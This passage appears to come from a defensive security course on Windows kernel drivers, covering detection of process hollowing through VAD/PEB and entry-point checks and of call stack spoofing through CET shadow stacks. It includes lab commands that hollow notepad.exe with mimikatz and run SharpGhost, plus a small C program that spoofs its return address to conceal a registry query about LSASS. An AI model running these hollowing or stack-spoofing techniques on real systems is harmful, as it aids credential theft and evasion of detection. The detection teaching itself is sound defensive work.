The recursive function `inspectVadTree` now takes five parameters, including `SearchString`, a pointer to a [`UNICODE_STRING`](https://learn.microsoft.com/en-us/windows/win32/api/ntdef/ns-ntdef-_unicode_string) which will represent the main image's name, and a `boolean` output parameter that indicates whether the process is hollowed or not. The function will `recursively` iterate through the VAD tree and search for the region corresponding to the process image `using its name`. We will also use the `FileIsExe` (defined in `utils.h`) function to verify that the file has a `.exe` extension. Once the entry is found, we initiate the analysis to verify the consistency of its VPN with the one reported by the PEB using the `inspectPeb` function.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            The <code>NullifyLastDigit</code> function is defined in the <code>utils.h</code> header file.
        </p>
    </div>
</div>


```cpp
BOOLEAN inspectVadTree(RTL_BALANCED_NODE* Node,
	PEPROCESS Process,
	HANDLE ProcessId,
	PUNICODE_STRING SearchString,
	BOOLEAN* isProcessHollowed
) {

	if (Node == NULL) {
		return FALSE;
	}

	PMMVAD Vad = (PMMVAD)Node;
	if (Vad == NULL || !MmIsAddressValid(Vad))
	{
		return FALSE;
	}

	SUBSECTION* subsectionAddr = (SUBSECTION*)*(PVOID*)((PUCHAR)Vad + SUBSECTION_OFFSET);

	if (MmIsAddressValid(subsectionAddr)) {
		PVOID ControlAreaAddr = *(PVOID*)(((PUCHAR)subsectionAddr + CONTROL_AREA_OFFSET));

		if (MmIsAddressValid(ControlAreaAddr))
		{
			SEGMENT* segmentAddr = *(SEGMENT**)(((PUCHAR)ControlAreaAddr + SEGMENT_OFFSET));

			if (MmIsAddressValid(segmentAddr)) {

				PVOID filePointer = (PVOID*)((PUCHAR)ControlAreaAddr + FILE_POINTER_OFFSET);
				PVOID fileObjectPointer = *(PVOID*)filePointer;

				FILE_OBJECT* fileObject = (FILE_OBJECT*)NullifyLastDigit((ULONG64)fileObjectPointer);

				if (MmIsAddressValid(fileObject)) {

					if (UnicodeStringContains(&fileObject->FileName, SearchString->Buffer) && FileIsExe(&fileObject->FileName)) {
						
						*isProcessHollowed = inpectPeb(Process, (ULONG64)Vad->StartingVpn);
					
					}
				}
			}
		}
	}

	inspectVadTree(Node->Left, Process, ProcessId, SearchString, isProcessHollowed);
	inspectVadTree(Node->Right, Process, ProcessId, SearchString, isProcessHollowed);

	return FALSE;
}
```

The notification callback will now, for each newly created thread, convert the process name associated with the thread from `char*` to `UNICODE_STRING`, and `then initiate the inspection of the VAD to look for signs of process hollowing`.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            For the sake of simplicity, we will use the undocumented <code>PsGetProcessImageFileName</code> function whose prototype is defined in <code>utils.h</code>. However, it is worth noting that this function only returns <code>the first 15 characters</code> of the process's ANSI name.
        </p>
    </div>
</div>


```cpp
VOID ThreadCreationNotification(
	_In_ HANDLE ProcessId,
	_In_ HANDLE ThreadId,
	_In_ BOOLEAN Create
) {

	UNREFERENCED_PARAMETER(ThreadId);

	if (Create)
	{
		PEPROCESS Process;
		NTSTATUS status = PsLookupProcessByProcessId(ProcessId, &Process);
		if (!NT_SUCCESS(status))
		{
			DbgPrint("[-] PsLookupProcessByProcessId failed: 0x%X\n", status);
			return;
		}

		RTL_AVL_TREE* VadRoot;
		VadRoot = (RTL_AVL_TREE*)((PUCHAR)Process + VAD_ROOT_OFFSET);

		if (!MmIsAddressValid(VadRoot))
		{
			DbgPrint("Invalid VadRoot address: %p\n", VadRoot);
			return;
		}

		char* fileName = PsGetProcessImageFileName(Process);

		if (fileName != NULL) {

			ANSI_STRING ansiString;
			RtlInitAnsiString(&ansiString, fileName);

			UNICODE_STRING unicodeString;
			RtlZeroMemory(&unicodeString, sizeof(UNICODE_STRING));

			status = RtlAnsiStringToUnicodeString(&unicodeString, &ansiString, TRUE);

			if (NT_SUCCESS(status)) {

				BOOLEAN isProcessHollowed;

				inspectVadTree(VadRoot->BalancedRoot, Process, ProcessId, &unicodeString, &isProcessHollowed);
				RtlFreeUnicodeString(&unicodeString);

				if (isProcessHollowed) {
					DbgPrint("[!] Hollowed Process Detected\n"
						"[*] Process Name: %s\n"
						"[*] Process PID %d\n"
						"[*] Killing process...\n",
						fileName,
						ProcessId
					);
					TerminateProcess(ProcessId);
				}
			}
		}
	}
}
```

The `DriverEntry` and `DriverUnload` routines are only responsible for `setting` and `unsetting` the `callback functions` for thread `creation`/`termination` notification callbacks.

```cpp
VOID DriverUnload(PDRIVER_OBJECT DriverObject)
{
	UNREFERENCED_PARAMETER(DriverObject);
	NTSTATUS status = PsRemoveCreateThreadNotifyRoutine(ThreadCreationNotification);

	if (NT_SUCCESS(status)) {
		DbgPrint("[*] Thread notification routine removed...\n");
	}

	DbgPrint("[*] Driver unloaded...\n");
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{
	UNREFERENCED_PARAMETER(RegistryPath);

	NTSTATUS status;

	status = PsSetCreateThreadNotifyRoutine(ThreadCreationNotification);

	if (!NT_SUCCESS(status))
	{
		DbgPrint("Failed to set process notify routine\n");
		return status;
	}

	DriverObject->DriverUnload = DriverUnload;

	DbgPrint("[*] Driver loaded successfully...\n");

	return STATUS_SUCCESS;
}
```

Once the driver is compiled without any issues, we deploy it onto the test machine using `deploy.ps1`:

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 HollowMonitor
```

Once the driver is deployed, we run the same command again on the test machine to perform the Process Hollowing technique on `notepad.exe`.

```powershell
PS C:\> Start-Hollow -Sponsor C:\Windows\System32\notepad.exe -Hollow .\mimikatz.exe -ParentPID 8316 -Verbose
```

`The TTP is immediately detected` by the defensive driver:

```shell
[!] Hollowed Process Detected
[*] Process Name: notepad.exe
[*] Process PID 4796
[*] Killing process...
```

![Debugger output indicates a hollowed process detected for notepad.exe with PID 6552, followed by process termination. PowerShell window running Start-Hollow with verbose output shows steps like opening file, creating sections, duplicating sections to sponsor, and creating hollow main thread. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-050.png)

It is also important to note that this method will be effective against `Process Ghosting` which is `a technique derived from Process Hollowing`, which similarly creates an inconsistency between the process's VAD tree and the LDR structure of its PEB structure:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts> .\SharpGhost.exe -real .\mimikatz.exe
```

```shell
[*] Driver loaded successfully...
[!] Hollowed Process Detected
[*] Process Name: tmp6CC8.tmp
[*] Process PID 6884
[*] Killing process...
```

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 HollowMonitor
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Detecting Process Hollowing through process's memory regions analysis aligns with MITRE D3FEND techniques such as 
            <a href="https://d3fend.mitre.org/technique/d3f:MemoryBoundaryTracking/">Memory Boundary Tracking (D3-MBT)</a> and 
            <a href="https://d3fend.mitre.org/technique/d3f:ProcessSelf-ModificationDetection/">Process Self-Modification Detection (D3-PSMD)</a>. 
            These techniques involve monitoring memory boundaries and detecting processes that modify their own structures at runtime to identify malicious code injection activities.
        </p>
    </div>
</div>

---

## Thread and Process Entry Points Comparison

Another approach to detecting process hollowing and uncovering anomalies involves comparing the `Win32StartAddress` field from the calling thread’s `ETHREAD` structure with the `TransferAddress` contained in the `ExportedImageInformation` member. 

The `TransferAddress` represents the `original entry point of a module` and, as previously noted, is embedded within the underlying MMVAD-related structures, whereas `Win32StartAddress` indicates the entry point of the `module that initiated the thread`. Even if the main module's entry point is corrupted in user mode, `TransferAddress` remains `intact`. Thus, the initial module's entry point can be retrieved from this member.

Both members should hold identical values under normal conditions. For instance, let's take the example of a normal `PING.exe` process, First, we retrieve the address of the process’s kernel object, which is here `ffffd08df2992080`. Next, we switch the context to this process using `.process`, and retrieve the address of the root node of its VAD tree:

```shell
0: kd> !process 0 0 ping.exe
PROCESS ffffd08df2992080
    SessionId: 1  Cid: 1fe8    Peb: 61b2a84000  ParentCid: 1160
    DirBase: a7af6000  ObjectTable: ffff9d075c648280  HandleCount:  74.
    Image: PING.EXE
	
0: kd> .process ffffd08df2992080
Implicit process is now ffffd08d`f2992080
WARNING: .cache forcedecodeuser is not enabled


0: kd> dt _EPROCESS ffffd08df2992080 VadRoot.root
nt!_EPROCESS
   +0x7d8 VadRoot      : 
      +0x000 Root         : 0xffffd08d`f160da20 _RTL_BALANCED_NODE
```

With the root address and the `!vad` command, we can locate the VAD that describes the memory region containing the `ping.exe` image within the process's VAD tree:

```shell
0: kd> !vad 0xffffd08d`f160da20
VAD             Level         Start             End              Commit

<SNIP>

ffffd08df160bea0  2       7ff642f30       7ff642f3a               3 Mapped  Exe  EXECUTE_WRITECOPY  \Windows\System32\PING.EXE

<SNIP>
```

In the following way, we can list the kernel object addresses (of type `ETHREAD`) for all threads belonging to the `ping.exe` process:

```shell
0: kd> dx @$curprocess.Threads.Select(k => &k.KernelObject)
@$curprocess.Threads.Select(k => &k.KernelObject)                
    [0xc10]          : 0xffffd08df200b080 [Type: _ETHREAD *]
    [0x974]          : 0xffffd08df0d9a080 [Type: _ETHREAD *]
    [0xd70]          : 0xffffd08df4303080 [Type: _ETHREAD *]
    [0x1fb4]         : 0xffffd08deede7040 [Type: _ETHREAD *]
    [0x1c4c]         : 0xffffd08df42f3080 [Type: _ETHREAD *]
	
```

If we inspect the value of the `Win32StartAddress` member of one of these threads, we obtain the address of the entry point of the module from which the thread was initiated. In this case, it's a thread originating from `ping.exe`, so it holds the entry point address of this same process:

```shell
0: kd> dt _ETHREAD 0xffffd08df200b080 Win32StartAddress
nt!_ETHREAD
   +0x4d0 Win32StartAddress : 0x00007ff6`42f335f0 Void
```

This same value can be retrieved from the `TransferAddress` member within the `ExportedImageInformation` structure, which represents the entry point address of the `ping.exe` image.

```shell
0: kd> dx ((_MMVAD*)0xffffd08df160bea0)->Subsection->ControlArea->Segment->u2.ImageInformation->ExportedImageInformation.TransferAddress

<SNIP> : 0x7ff642f335f0 [Type: void *]
```

Now, let’s examine a hollowed `notepad.exe` process. Similarly, we will inspect the value of the `Win32StartAddress` member of its single thread:

```shell
0: kd> !process 0 0 notepad.exe
PROCESS ffffd08df1bd0080
    SessionId: 1  Cid: 0414    Peb: 52bd65000  ParentCid: 1878
    DirBase: 12bf72000  ObjectTable: ffff9d076245ae40  HandleCount: 184.
    Image: notepad.exe

0: kd> .process ffffd08df1bd0080
Implicit process is now ffffd08d`f1bd0080
WARNING: .cache forcedecodeuser is not enabled

0: kd> dx @$curprocess.Threads.Select(k => &k.KernelObject)
@$curprocess.Threads.Select(k => &k.KernelObject)                
    [0x3f4]          : 0xffffd08df1b90080 [Type: _ETHREAD *]
```

We observe that the thread’s claimed entry point is not the one belonging to the `notepad.exe` module, but rather the entry point of the `mimikatz.exe` payload:

```shell
0: kd> dx ((_ETHREAD*)0xffffd08df1b90080)->Win32StartAddress

<SNIP> : 0x400bcd0c [Type: void *]
```

This value differs from the `TransferAddress` value, which is the legitimate entry point of `notepad.exe` and has remained unchanged. This discrepancy is also a notable IOC (Indicator of Compromise) for Process Hollowing attacks.

```shell
0: kd> dx ((_MMVAD*)0xffffd08df1d02440)->Subsection->ControlArea->Segment->u2.ImageInformation->ExportedImageInformation.TransferAddress

<SNIP> : 0x7ff7e8203f40 [Type: void *]

```

Therefore, it is possible to design a kernel driver that, rather than comparing the main module’s base address in the VAD with the module address in the PEB, retrieves the `Win32StartAddress` from the current thread (using [`PsGetCurrentThread`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-psgetcurrentthread)) and compares it with the `TransferAddress` extracted by parsing the VAD that is actually describing the module.


# Shadow Stacks against Call Stack Spoofing

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Note: This section is for <code>informational purposes</code> only. You are not expected to follow it on the VMs, as they do not implement the technology being discussed.</p>
    </div>
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
           Checking the Shadow Stack for anomaly detection aligns with MITRE D3FEND’s <a href="https://d3fend.mitre.org/technique/d3f:ShadowStackComparisons/">Shadow Stack Comparisons (D3-SSC)</a> technique.
        </p>
    </div>
</div>

The call stack offers valuable insights, including the sequence of function calls that led to a specific event. As an analyst, this structure can be useful not only for tracing the origin of calls, as demonstrated in the previous section, but `also for identifying suspicious or illogical call patterns`. 

A malicious program may attempt to corrupt or conceal the call stack during a specific event in order to mislead analysts or detection tools that rely on stack-based analysis. This technique, known as [Call Stack Spoofing](https://dtsec.us/2023-09-15-StackSpoofin), involves injecting fake stack frames or truncating the stack to obscure the true origin of an action. Tampering can occur in several ways, such as assigning a thread a pre-fabricated call stack. However, executing such spoofing is complex, particularly on x64 systems, where the [calling convention introduces additional complexity](https://offensivecraft.wordpress.com/2023/02/11/the-stack-series-the-x64-stack/).

Notable examples of this technique include [Cobalt Strike's CallStackMasker](https://github.com/Cobalt-Strike/CallStackMasker) and [klezVirus' SilentMoonWalk](https://github.com/klezVirus/SilentMoonwalk).

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Stack spoofing is not explicitly categorized within the MITRE ATT&CK framework but is closely related to Process Injection techniques such as 
            <a href="https://attack.mitre.org/techniques/T1055/003/">Thread Execution Hijacking (T1055.003)</a> and 
            <a href="https://attack.mitre.org/techniques/T1055/005/">Thread Local Storage Injection (T1055.005)</a>, 
            which involve manipulating the execution flow of processes to inject malicious code.
        </p>
    </div>
</div>

---

## Control-Flow Enforcement Technology (CET) 

<a href="https://research.meekolab.com/control-flow-enforcement-on-windows-with-cfg-and-intel-cet">Control-Flow Enforcement Technology (CET)</a> is an Intel-specific security feature designed to prevent control-flow attacks such as ROP by verifying the integrity of return addresses. It relies, among other things, on a <a href="https://en.wikipedia.org/wiki/Shadow_stack">Shadow Stack</a>, a protected and non-writable memory region whose top is tracked by a dedicated `Shadow Stack Pointer (SSP)`, similar to how the RSP points to the top of the regular stack in x64. In CET-enabled applications, each thread maintains a shadow version of its call stack, and any return to an address not present in this shadow stack results in the application's termination. AMD offers a similar mechanism called `AMD Shadow Stack`, introduced with Zen 3 processors, but `CET remains exclusive to Intel platforms`.

<div class="alert alert-warning fade show" role="alert">
	<i class="mdi mdi-information-outline mr-2"></i>CET is a recent technology that requires hardware support, available only on Intel CPUs starting from the 11th-generation (Tiger Lake) and on AMD CPUs beginning with the Zen 3 architecture.
</div>

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">To enable CET in your Windows VM with a compatible CPU, you must enable <code>VT-x/EPT or AMD-V/RVI virtualization</code> in your hypervisor. In VMware, this can be done by navigating to <code>Virtual Machine Settings → Processors → Virtualize Intel VT-x/EPT or AMD-V/RVI</code>.  
If you encounter the "<code>Virtualized Intel VT-x/EPT is not supported on this platform</code>" error, you will need to disable the Hyper-V feature on your host Windows machine.<p>
    </div>
</div>
 
<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">On a CET-compatible platform, a program can be compiled with CET compatibility using the <a href="https://learn.microsoft.com/en-us/cpp/build/reference/cetcompat?view=msvc-160"><code>/CETCOMPAT</code></a> option.<p></div>
</div>

Using `System Informer` (run as Administrator and with the `CET` column enabled), we can view all currently running CET-compatible processes:

![Task manager view showing processes like svchost.exe, msedge.exe, conhost.exe, and vmtoolsd.exe with PIDs and memory usage. All processes have "CET" in the CET column. Descriptions include "Host Process for Windows Services" and "Microsoft Edge."](images/module-303-051.png)

The activation states of CET mitigation are described in `MitigationFlags2Values` in `EPROCESS`:

```shell
0: kd> dx ((_EPROCESS*)0xffffe70be8fae300)->MitigationFlags2Values

  <SNIP>
  [+0x000 (14:14)] CetUserShadowStacks : 0x1 [Type: unsigned long]
  [+0x000 (15:15)] AuditCetUserShadowStacks : 0x0 [Type: unsigned long]
  [+0x000 (16:16)] AuditCetUserShadowStacksLogged : 0x0 [Type: unsigned long]
  [+0x000 (17:17)] UserCetSetContextIpValidation : 0x1 [Type: unsigned long]
  [+0x000 (18:18)] AuditUserCetSetContextIpValidation : 0x0 [Type: unsigned long]
  [+0x000 (19:19)] AuditUserCetSetContextIpValidationLogged : 0x0 [Type: unsigned long]
  [+0x000 (20:20)] CetUserShadowStacksStrictMode : 0x0 [Type: unsigned long]
  [+0x000 (21:21)] BlockNonCetBinaries : 0x0 [Type: unsigned long]
  [+0x000 (22:22)] BlockNonCetBinariesNonEhcont : 0x0 [Type: unsigned long]
  <SNIP>
  [+0x000 (30:30)] CetDynamicApisOutOfProcOnly : 0x1 [Type: unsigned long]
  [+0x000 (31:31)] UserCetSetContextIpValidationRelaxedMode : 0x0 [Type: unsigned long]
```

We can, therefore, enumerate all CET-compatible processes in WinDbg using the following two commands:

```shell
0: kd> dx @$processList = Debugger.Utility.Collections.FromListEntry(*(nt!_LIST_ENTRY*)&(nt!PsActiveProcessHead), "nt!_EPROCESS", "ActiveProcessLinks")
	<SNIP>

0: kd> dx @$processList.Where(p => p.MitigationFlags2Values.CetUserShadowStacks == 0x1).Select(p => (char*)p.ImageFileName)

    [0x0]            : 0xffffc2813956a5e8 : "smss.exe" [Type: char *]
    [0x1]            : 0xffffc281394436e8 : "csrss.exe" [Type: char *]
    [0x2]            : 0xffffc2813a6e3628 : "wininit.exe" [Type: char *]
    [0x3]            : 0xffffc2813a6e86e8 : "csrss.exe" [Type: char *]
    [0x4]            : 0xffffc2813a76c628 : "winlogon.exe" [Type: char *]
    [0x5]            : 0xffffc2813a76f668 : "services.exe" [Type: char *]
	<SNIP>
```

The shadow stack is not an exact replica of the regular stack. `It contains only return addresses`, excluding local variables and parameters, which makes it simpler to analyze. In the example below, the shadow stack mirrors the return addresses of an unaltered stack:

![Diagram comparing Stack and Shadow Stack. Stack shows RSP pointing to Program.exe+0x5c, with entries like kernel32!BaseThreadInitThunk+0x14 and ntdll!RtlUserThreadStart+0x21. Shadow Stack shows SSP with similar entries.](images/module-303-053.png)

In the previous section, we developed a mechanism to detect threads whose call stack start address does not originate from an `Ntdll.dll` region, allowing us to identify code injections. A worst-case scenario would be malware successfully injecting code while spoofing the thread’s base address to make it appear as part of `Ntdll.dll`, bypassing our detection.

In the case below, the call stack has been altered and no longer matches the Shadow Stack, which contains unbacked addresses, suggesting a `possible code injection`:

![Diagram comparing Counterfeit Stack and Shadow Stack. Counterfeit Stack shows RSP pointing to Program.exe+0x5c with entries like kernel32!BaseThreadInitThunk+0x14. Shadow Stack shows SSP pointing to ws2_32!WSAStartup+0x2a with additional addresses.](images/module-303-052.png)

The Shadow Stack Pointer (SSP) for each calling thread in an `Intel CET-compatible` process is stored in the [Model Specific Register (MSR)](https://en.wikipedia.org/wiki/Model-specific_register) named `MSR_IA32_PL3_SSP`. We can retrieve its value using the [__readmsr](https://learn.microsoft.com/en-us/cpp/intrinsics/readmsr?view=msvc-170) intrinsic function.

The top of the shadow stack can be retrieved as follows:

```cpp
PVOID ssp = (PVOID)__readmsr(MSR_IA32_PL3_SSP);
```

We can then develop a method for traversing the shadow stack for each newly created thread:

```cpp
PVOID ssp = (PVOID)__readmsr(MSR_IA32_PL3_SSP);
char* processName = PsGetProcessImageFileName(eProcess);
DbgPrint("\n[*] Process Name: %s, Thread ID: %d, SSP: %p\n", processName, ThreadId, ssp);

if ((ssp != 0x0) && (ssp != NULL)) {

	DbgPrint("[*] Shadow Stack:\n");

	DWORD_PTR actual = (DWORD_PTR)ssp;
	DWORD_PTR LastFrame = NULL;

	if (MmIsAddressValid((PVOID)actual)) {
		do {
			__try {
				if (*(PVOID*)actual == NULL) {
					break;
				}
				DbgPrint("[+] Frame: %p\n", *(PVOID*)actual);
				LastFrame = actual;
				actual += sizeof(PVOID);
			}
			__except (EXCEPTION_EXECUTE_HANDLER) {
				DbgPrint("[!] Exception occurred\n");
				break;
			}
		} while (MmIsAddressValid((PVOID)actual));
	}
	else {
		DbgPrint("[!] Invalid address\n");
	}
}
```

In WinDbg's output, we can view the Shadow Stack for each newly created thread of an Intel CET‑enabled process when combining the shadow stack traversal method with a thread creation notification callback:

```shell
[*] Process Name: svchost.exe, Thread ID: 1464, SSP: 0000007D9B1FEF88
[*] Shadow Stack:
[+] Frame: 00007FFD23402BD9
[+] Frame: 00007FFD23402A66
[+] Frame: 00007FFD18EEF451
[+] Frame: 00007FFD18EF0FA1
[+] Frame: 00007FFD18EF165D
[+] Frame: 00007FFD18ED649F

[*] Process Name: svchost.exe, Thread ID: 10228, SSP: 0000007D9B4FEFB8
[*] Shadow Stack:
[+] Frame: 00007FFD18ED4C49
[+] Frame: 00007FFD23402BD9
[+] Frame: 00007FFD23402A66
[+] Frame: 00007FFD18F00D0C
[+] Frame: 00007FFD18ED405E
[+] Frame: 00007FFD18EC210F
[+] Frame: 00007FFD23400EBC
[+] Frame: 00007FFD23453720
[+] Frame: 00007FFD2343D79A
[+] Frame: 00007FFD22DE7374
[+] Frame: 00007FFD2343CC91
[+] Frame: 00007FFD2343CC91
```

---

## Shadow Stacks against Stack Spoofing

Let's now take a look at how we can implement a `kernel-integrated` counter-attack mechanism against `Stack Spoofing`.

[ShadowStackWalk](https://github.com/gabriellandau/ShadowStackWalk) by [@gabriellandau](https://github.com/gabriellandau) is a great tool for showcasing corrupted call stacks using Shadow Stack analysis from user mode. An in-depth article about this tool is available [here](https://www.elastic.co/security-labs/finding-truth-in-the-shadows). The tool deliberately corrupts the call stack in two ways: by trimming the stack and nullifying the return address, and by masking the `main` frame. It then attempts to unwind the stack using three different methods: [StackWalk64](https://learn.microsoft.com/en-us/windows/win32/api/dbghelp/nf-dbghelp-stackwalk64), [CaptureStackBackTrace](https://learn.microsoft.com/en-us/windows/win32/debug/capturestackbacktrace), and `shadow stack unwinding`. The output highlights discrepancies between the manipulated stack and the shadow stack.

![Console output spoofing call stack for ShadowStackWalk.exe. Shows CaptureStackBackTrace, StackWalk64, and CET Stack with paths to ShadowStackWalk.exe and addresses. Includes entries for kernel32.dll!BaseThreadInitThunk and ntdll.dll!RtlUserThreadStart.](images/module-303-055.png)

We now aim to implement this detection technique directly in the kernel, focusing on a specific sensitive activity where the call stack can be analyzed to determine whether it has been tampered with.

Let's consider a simple example: a program that checks whether `Protected Process Light (PPL)` is enabled for `lsass.exe` by querying the registry. To hide the origin of this request, it truncates its own call stack by replacing the return address with `0xDEADBEEF` at the moment the query is done with `RegQueryValueEx`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">This stack spoofing method is <code>unclean</code> and introduces several <code>inconsistencies</code> in normal stack unwinding, but it effectively conceals previous calls, highlighting the relevance of shadow stack analysis in this context.</p>
    </div>
</div>

To enable PPL protection for `lsass.exe`, the `AuditLevel` value can be added to its corresponding registry key:

![Registry editor showing path HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\LSASS.exe\AuditLevel. The AuditLevel is set as REG_DWORD with a value of 0x00000008 (8).](images/module-303-054.png)

Here's a simple example of code that queries this registry key while spoofing its thread stack to conceal the origin of the function call:

```c
#include <Windows.h>
#include <stdio.h>
#include <intrin.h>

void functionToCall() {

    PVOID* pReturnAddress = (PVOID*)_AddressOfReturnAddress();

    PVOID originalReturnAddress = *pReturnAddress;

    *(pReturnAddress) = (PUCHAR)0xDEADBEEF;

    HKEY hKey;
    LPCWSTR subKey = L"SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\LSASS.exe";

    LPCWSTR valueName = L"AuditLevel";
    DWORD data;
    DWORD dataSize = sizeof(data);

    LONG result = RegOpenKeyEx(HKEY_LOCAL_MACHINE, subKey, 0, KEY_QUERY_VALUE, &hKey);
    if (result != ERROR_SUCCESS) {
        printf("Error opening registry key: %ld\n", result);
        return;
    }

    result = RegQueryValueEx(hKey, valueName, NULL, NULL, (LPBYTE)&data, &dataSize);
    if (result != ERROR_SUCCESS) {
        printf("Error reading registry key value: %ld\n", result);
        RegCloseKey(hKey);
        return;
    }

    printf("Registry key value: %lu\n", data);

    RegCloseKey(hKey);    

	Sleep(100000);
  
	*(pReturnAddress) = originalReturnAddress;
}

void CreateSpoofedThread() {

	HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)functionToCall, NULL, 0, NULL);
	WaitForSingleObject(hThread, INFINITE);
}

int main() {

    CreateSpoofedThread();

    printf("Back to main function.\n");

    return 0;
}
```

We've added a `Sleep(100000)` so we can see how the stack has been truncated and its base address spoofed:

![Thread information showing TID 14044 and 45736 for StackSpooferCpp.exe. Start addresses are functionToCall and mainCRTStartup. Stack for thread 14044 includes ntdll.dll!NtDelayExecution, ntdll.dll!RtlDelayExecution, KernelBase.dll!SleepEx, and 0xdeadbeef.](images/module-303-056.png)

On the driver side, we have registered a callback with `CmRegisterCallbackEx` to capture queries to the registry. For each call, we want to know more about the context that led to the request for this register key, and as part of this analysis we scan the call stack to identify a function call sequence or an unbacked call origin. 

So, in the following callback function, we'll scan the Shadow Stack and the thread's initial stack, then inspect the first frame address of `both stacks` and check if they're identical. Otherwise, we'll alert about the `non-integrity of the call stack`:

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>ThreadsShadowStack</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\ThreadsShadowStack.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

```cpp
NTSTATUS callbackRoutine(PVOID CallbackContext, PVOID Argument1, PVOID Argument2) {

	UNREFERENCED_PARAMETER(CallbackContext);

	NTSTATUS status;
	PREG_QUERY_VALUE_KEY_INFORMATION queryValueInfo;
	PCUNICODE_STRING regPath;
	WCHAR ValueName[260];
	REG_NOTIFY_CLASS notifyClass = (REG_NOTIFY_CLASS)(ULONG_PTR)Argument1;

	switch (notifyClass) {

	case RegNtPreQueryValueKey:

		queryValueInfo = (PREG_QUERY_VALUE_KEY_INFORMATION)Argument2;
		if (queryValueInfo == NULL || queryValueInfo->Object == NULL) {
			break;
		}

		status = CmCallbackGetKeyObjectIDEx(
			&cookie,
			queryValueInfo->Object,
			NULL,
			&regPath,
			0
		);

		if (!NT_SUCCESS(status) || regPath == NULL || regPath->Length == 0 || !MmIsAddressValid(regPath->Buffer)) {
			break;
		}
		else {

			if (UnicodeStringContains((PUNICODE_STRING)regPath, L"LSASS.exe")) {

				PUNICODE_STRING imageFileName;
				status = SeLocateProcessImageName(PsGetCurrentProcess(), &imageFileName);
				if (!NT_SUCCESS(status)) {
					DbgPrint("[X] SeLocateProcessImageName failed...\n");
					break;
				}
				DbgPrint("[*] Process Path: %wZ\n", imageFileName);

				size_t len = min(ARRAYSIZE(ValueName) - 1, regPath->Length / sizeof(WCHAR));
				wcsncpy_s(ValueName, ARRAYSIZE(ValueName), regPath->Buffer, len);
				ValueName[len] = L'\0';
				DbgPrint("[*] Key Name: %ws\n", ValueName);

				PVOID ssp = (PVOID)__readmsr(MSR_IA32_PL3_SSP);
				PVOID stackFrames[MAX_STACK_FRAMES];
				ULONG framesCaptured = RtlWalkFrameChain(stackFrames, MAX_STACK_FRAMES, RTL_WALK_USER_MODE_STACK);
				PVOID shadowStackFrames[MAX_STACK_FRAMES];
				ULONG shadowStackFramesCount = 0;

				if ((ssp != 0x0) && (ssp != NULL)) {

					DWORD_PTR lastFrame = NULL;

					DWORD_PTR actual = (DWORD_PTR)ssp;

					if (MmIsAddressValid((PVOID)actual)) {
						do {
							__try {
								if (*(PVOID*)actual == NULL) {
									break;
								}
								lastFrame = (DWORD_PTR)(*(PVOID*)actual);
								shadowStackFrames[shadowStackFramesCount] = (PVOID)(*(PVOID*)actual);
								shadowStackFramesCount += 1;
								actual += sizeof(PVOID);
							}
							__except (EXCEPTION_EXECUTE_HANDLER) {
								DbgPrint("[!] Exception occurred\n");
								break;
							}
						} while (MmIsAddressValid((PVOID)actual));

						if (framesCaptured > 0) {
							if ((DWORD_PTR)(stackFrames[framesCaptured - 1]) != (DWORD_PTR)lastFrame) {

								DbgPrint("[!] Anomaly detected in process stack !\n");
								
								DbgPrint("[*] Stack obtained with RtlWalkFrameChain:\n");
								for (ULONG i = 0; i < framesCaptured; i++) {
									DbgPrint("\t\tFrame %d: 0x%p\n", i, stackFrames[i]);
								}

								DbgPrint("[*] Shadow Stack:\n");
								for (ULONG i = 0; i < shadowStackFramesCount; i++) {
									DbgPrint("\t\tFrame %d: 0x%p\n", i, shadowStackFrames[i]);
								}
							}
						}
					}
					else {
						DbgPrint("[!] Invalid address\n");
					}
				}
			}

			CmCallbackReleaseKeyObjectIDEx(regPath);
		}

	default:
		break;
	}

	return STATUS_SUCCESS;
}
```

After the program runs, the callback examines both stacks and identifies a mismatch at the time of the event. This indicates that the program is attempting to conceal the origin of its calls. The first stack frame has clearly been tampered with and replaced by `0xDEADBEEF`:

```shell
[*] Driver sucessfully loaded...
[*] Process Path: \Device\HarddiskVolume3\Kernel-Telemetry-Test\Arteficts\StackSpooferCpp.exe
[*] Key Name: \REGISTRY\MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\LSASS.exe
[!] Anomaly detected in process stack !
[*] Stack obtained with RtlWalkFrameChain:
		Frame 0: 0x00007FF85E82D7D4
		Frame 1: 0x00007FF85C466F01
		Frame 2: 0x00007FF85C4EB9C9
		Frame 3: 0x00007FF85C46685E
		Frame 4: 0x00007FF759801108
		Frame 5: 0x00000000DEADBEEF    <----
[*] Shadow Stack:
		Frame 0: 0x00007FF85C466F01
		Frame 1: 0x00007FF85C4EB9C9
		Frame 2: 0x00007FF85C46685E
		Frame 3: 0x00007FF759801108
		Frame 4: 0x00007FF85C847374
		Frame 5: 0x00007FF85E7DCC91
		
```

Even when using more advanced call stack masking techniques, `the Shadow Stack remains intact` and provides information on the `real frames` that triggered the event.

